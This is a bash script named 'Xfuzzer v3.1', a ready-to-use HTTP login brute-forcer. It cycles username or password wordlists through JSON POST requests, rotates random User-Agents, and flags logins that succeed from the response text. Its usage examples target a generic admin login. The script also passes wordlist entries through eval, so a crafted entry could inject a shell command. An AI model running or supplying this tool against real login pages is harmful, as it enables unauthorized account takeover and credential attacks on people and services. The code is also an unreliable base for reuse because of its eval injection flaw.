#!/bin/bash
# Xfuzzer v3.1 - Ultimate HTTP Brute Force Tool by Anas Education
# Default settings: JSON + Random User-Agent

# Colors
RED='\033[0;91m'
GREEN='\033[0;92m'
YELLOW='\033[0;93m'
BLUE='\033[0;94m'
PURPLE='\033[0;95m'
CYAN='\033[0;96m'
NC='\033[0m'

# Banner
echo -e "${RED}"
cat << "EOF"
╔══════════════════════════════════════════╗
║               XFUZZ v3.1                 ║
║         Ultimate Brute Forcer            ║
║           by Anas Education              ║
╚══════════════════════════════════════════╝
EOF
echo -e "${NC}"

# 🎯 DEFAULT SETTINGS - Applied automatically
DEFAULT_HEADERS=("Content-Type: application/json")
DEFAULT_RANDOM_UA=true
DEFAULT_THREADS=20
DEFAULT_TIMEOUT=5

# Variables
MODE=""
USER_WORDLIST=""
PASS_WORDLIST=""
FIXED_USER=""
FIXED_PASS=""
URL=""
HEADERS=("${DEFAULT_HEADERS[@]}")
THREADS=$DEFAULT_THREADS
SHOW_ERRORS=false
DATA_RAW=""
METHOD="POST"
TIMEOUT=$DEFAULT_TIMEOUT
VERBOSE=false
OUTPUT_FILE=""
RESUME=false
RANDOM_UA=$DEFAULT_RANDOM_UA

# Create default user agents if not exists
USER_AGENT_FILE="user_agents.txt"
if [[ ! -f "$USER_AGENT_FILE" ]]; then
    cat > "$USER_AGENT_FILE" << 'EOF'
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36
Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36
Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36
Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0
Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1
Mozilla/5.0 (Linux; Android 10; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.162 Mobile Safari/537.36
EOF
    echo -e "${YELLOW}[*] Created default user agents file${NC}"
fi

# Function to show usage
show_usage() {
    echo -e "${YELLOW}"
    echo "Usage: $0 [OPTIONS] URL"
    echo ""
    echo "OPTIONS:"
    echo "  --mode=MODE              1=Brute Username, 2=Brute Password (REQUIRED)"
    echo "  --user-wordlist=FILE     Wordlist for usernames (mode 1)"
    echo "  --pass-wordlist=FILE     Wordlist for passwords (mode 2)"  
    echo "  --fixed-user=USER        Fixed username (mode 2)"
    echo "  --fixed-pass=PASS        Fixed password (mode 1)"
    echo "  -H, --header=HEADER      Add custom header (overrides defaults)"
    echo "  --no-random-ua           Disable random user agent"
    echo "  -t, --threads=NUM        Number of threads (default: $DEFAULT_THREADS)"
    echo "  --timeout=SEC            Request timeout (default: $DEFAULT_TIMEOUT)"
    echo "  --show-errors            Show error responses"
    echo "  --data-raw=DATA          Raw data to send (overrides JSON default)"
    echo "  --method=METHOD          HTTP method (default: POST)"
    echo "  -v, --verbose            Verbose output"
    echo "  -o, --output=FILE        Save results to file"
    echo "  --resume                 Resume previous attack"
    echo "  -h, --help               Show this help"
    echo ""
    echo "DEFAULT SETTINGS:"
    echo "  ✓ Content-Type: application/json"
    echo "  ✓ Random User-Agent: Enabled"
    echo "  ✓ Threads: $DEFAULT_THREADS"
    echo "  ✓ Timeout: ${DEFAULT_TIMEOUT}s"
    echo ""
    echo "EXAMPLES:"
    echo "  # Brute force passwords (SIMPLEST - uses all defaults)"
    echo "  $0 --mode=2 --pass-wordlist=passwords.txt --fixed-user=admin http://target.com/login"
    echo ""
    echo "  # Brute force usernames"
    echo "  $0 --mode=1 --user-wordlist=users.txt --fixed-pass=password123 http://target.com/login"
    echo -e "${NC}"
}

# Parse arguments
while [[ $# -gt 0 ]]; do
    case $1 in
        --mode=*)
            MODE="${1#*=}"
            ;;
        --user-wordlist=*)
            USER_WORDLIST="${1#*=}"
            ;;
        --pass-wordlist=*)
            PASS_WORDLIST="${1#*=}"
            ;;
        --fixed-user=*)
            FIXED_USER="${1#*=}"
            ;;
        --fixed-pass=*)
            FIXED_PASS="${1#*=}"
            ;;
        -H=*|--header=*)
            HEADERS+=("${1#*=}")
            ;;
        --no-random-ua)
            RANDOM_UA=false
            ;;
        -t=*|--threads=*)
            THREADS="${1#*=}"
            ;;
        --timeout=*)
            TIMEOUT="${1#*=}"
            ;;
        --show-errors)
            SHOW_ERRORS=true
            ;;
        --data-raw=*)
            DATA_RAW="${1#*=}"
            ;;
        --method=*)
            METHOD="${1#*=}"
            ;;
        -v|--verbose)
            VERBOSE=true
            ;;
        -o=*|--output=*)
            OUTPUT_FILE="${1#*=}"
            ;;
        --resume)
            RESUME=true
            ;;
        http://*|https://*)
            URL="$1"
            ;;
        -h|--help)
            show_usage
            exit 0
            ;;
        *)
            echo -e "${RED}[!] Unknown option: $1${NC}"
            show_usage
            exit 1
            ;;
    esac
    shift
done

# Validation
if [[ -z "$MODE" || -z "$URL" ]]; then
    echo -e "${RED}[!] Mode and URL are required!${NC}"
    show_usage
    exit 1
fi

if [[ "$MODE" == "1" && (-z "$USER_WORDLIST" || -z "$FIXED_PASS") ]]; then
    echo -e "${RED}[!] Mode 1 requires --user-wordlist and --fixed-pass${NC}"
    exit 1
fi

if [[ "$MODE" == "2" && (-z "$PASS_WORDLIST" || -z "$FIXED_USER") ]]; then
    echo -e "${RED}[!] Mode 2 requires --pass-wordlist and --fixed-user${NC}"
    exit 1
fi

# Show configuration
echo -e "${CYAN}[*] Configuration:${NC}"
echo -e "${CYAN}[*] Mode: $MODE ${NC}"
if [[ "$MODE" == "1" ]]; then
    echo -e "${CYAN}[*] Attack: Brute Force Usernames${NC}"
    echo -e "${CYAN}[*] User Wordlist: $USER_WORDLIST${NC}"
    echo -e "${CYAN}[*] Fixed Password: $FIXED_PASS${NC}"
else
    echo -e "${CYAN}[*] Attack: Brute Force Passwords${NC}"
    echo -e "${CYAN}[*] Pass Wordlist: $PASS_WORDLIST${NC}"
    echo -e "${CYAN}[*] Fixed Username: $FIXED_USER${NC}"
fi
echo -e "${CYAN}[*] Target: $URL${NC}"
echo -e "${CYAN}[*] Threads: $THREADS${NC}"
echo -e "${CYAN}[*] Timeout: ${TIMEOUT}s${NC}"
echo -e "${CYAN}[*] Headers: ${HEADERS[*]}${NC}"
echo -e "${CYAN}[*] Random User-Agent: $RANDOM_UA${NC}"
echo ""

# Prepare base curl command
prepare_base_cmd() {
    local base_cmd="curl -s --max-time $TIMEOUT -X $METHOD"
    
    for header in "${HEADERS[@]}"; do
        base_cmd+=" -H '$header'"
    done
    
    if [[ "$RANDOM_UA" == "true" ]]; then
        local random_ua=$(shuf -n 1 "$USER_AGENT_FILE")
        base_cmd+=" -H 'User-Agent: $random_ua'"
        if [[ "$VERBOSE" == "true" ]]; then
            echo -e "${YELLOW}[*] Using User-Agent: $random_ua${NC}" >&2
        fi
    fi
    
    if [[ -n "$DATA_RAW" ]]; then
        base_cmd+=" -d '$DATA_RAW'"
    else
        if [[ "$MODE" == "1" ]]; then
            base_cmd+=" -d '{\"username\":\"USER_PLACEHOLDER\",\"password\":\"$FIXED_PASS\"}'"
        else
            base_cmd+=" -d '{\"username\":\"$FIXED_USER\",\"password\":\"PASS_PLACEHOLDER\"}'"
        fi
    fi
    
    base_cmd+=" -w '|%{http_code}' '$URL'"
    echo "$base_cmd"
}

# Save results to file
save_result() {
    if [[ -n "$OUTPUT_FILE" ]]; then
        echo "$1" >> "$OUTPUT_FILE"
    fi
}

# Brute force function
brute_force() {
    local wordlist="$1"
    local placeholder="$2"
    local base_cmd="$3"
    local attack_type="$4"
    
    local total_lines=$(wc -l < "$wordlist" 2>/dev/null || echo "0")
    local counter=0
    local success_found=false
    local start_time=$(date +%s)
    
    echo -e "${YELLOW}[*] Starting $attack_type attack...${NC}"
    echo -e "${YELLOW}[*] Total items: $total_lines${NC}"
    echo -e "${YELLOW}[*] Start time: $(date)${NC}"
    echo ""
    
    if [[ ! -f "$wordlist" ]]; then
        echo -e "${RED}[!] Wordlist not found: $wordlist${NC}"
        return 1
    fi
    
    # Process each line
    while IFS= read -r item; do
        ((counter++))
        
        # Show progress every 500 attempts
        if (( counter % 500 == 0 )); then
            echo -e "${BLUE}[*] Progress: $counter/$total_lines${NC}"
        fi
        
        # Replace placeholder with current item
        local cmd="${base_cmd//$placeholder/$item}"
        
        # Execute request
        local result=$(eval "$cmd" 2>/dev/null)
        local response="${result%|*}"
        local http_code="${result#*|}"
        
        # Check for success indicators
        if [[ "$http_code" == "200" ]] && { 
            [[ "$response" == *"success"* ]] || 
            [[ "$response" == *"Success"* ]] || 
            [[ "$response" == *"true"* ]] || 
            [[ "$response" == *"authenticated"* ]] ||
            [[ "$response" == *"logged"* ]] ||
            [[ "$response" == *"welcome"* ]] ||
            [[ "$response" == *"redirect"* ]] ||
            [[ "$response" == *"Login Successful"* ]]; }; then
            
            local end_time=$(date +%s)
            local duration=$((end_time - start_time))
            
            echo -e "${GREEN}"
            echo "╔══════════════════════════════════════╗"
            echo "║             SUCCESS!                 ║"
            echo "╚══════════════════════════════════════╝"
            echo -e "${NC}"
            echo -e "${GREEN}[+] $attack_type Found: $item${NC}"
            echo -e "${GREEN}[+] HTTP Code: $http_code${NC}"
            echo -e "${GREEN}[+] Response: ${response:0:100}${NC}"
            echo -e "${GREEN}[+] Time elapsed: ${duration}s${NC}"
            echo -e "${GREEN}[+] Requests made: $counter${NC}"
            
            # Save to file
            save_result "SUCCESS: $attack_type=$item | Time=${duration}s | Requests=$counter"
            
            success_found=true
            break
        fi
        
        # Show errors if enabled
        if [[ "$SHOW_ERRORS" == "true" && "$http_code" != "200" ]]; then
            echo -e "${RED}[!] Failed: $item - HTTP $http_code${NC}"
        fi
        
        # Verbose output
        if [[ "$VERBOSE" == "true" && $((counter % 100)) -eq 0 ]]; then
            echo -e "${BLUE}[*] Testing: $item${NC}"
        fi
        
    done < "$wordlist"
    
    if [[ "$success_found" == "false" ]]; then
        local end_time=$(date +%s)
        local duration=$((end_time - start_time))
        echo -e "${RED}"
        echo "╔══════════════════════════════════════╗"
        echo "║           NO RESULTS FOUND           ║"
        echo "╚══════════════════════════════════════╝"
        echo -e "${NC}"
        echo -e "${YELLOW}[*] Time elapsed: ${duration}s${NC}"
        echo -e "${YELLOW}[*] Total requests: $counter${NC}"
    fi
}

# Main execution
BASE_CMD=$(prepare_base_cmd)

if [[ "$MODE" == "1" ]]; then
    brute_force "$USER_WORDLIST" "USER_PLACEHOLDER" "$BASE_CMD" "Username"
else
    brute_force "$PASS_WORDLIST" "PASS_PLACEHOLDER" "$BASE_CMD" "Password"
fi

echo -e "${CYAN}[*] Attack completed at $(date)${NC}"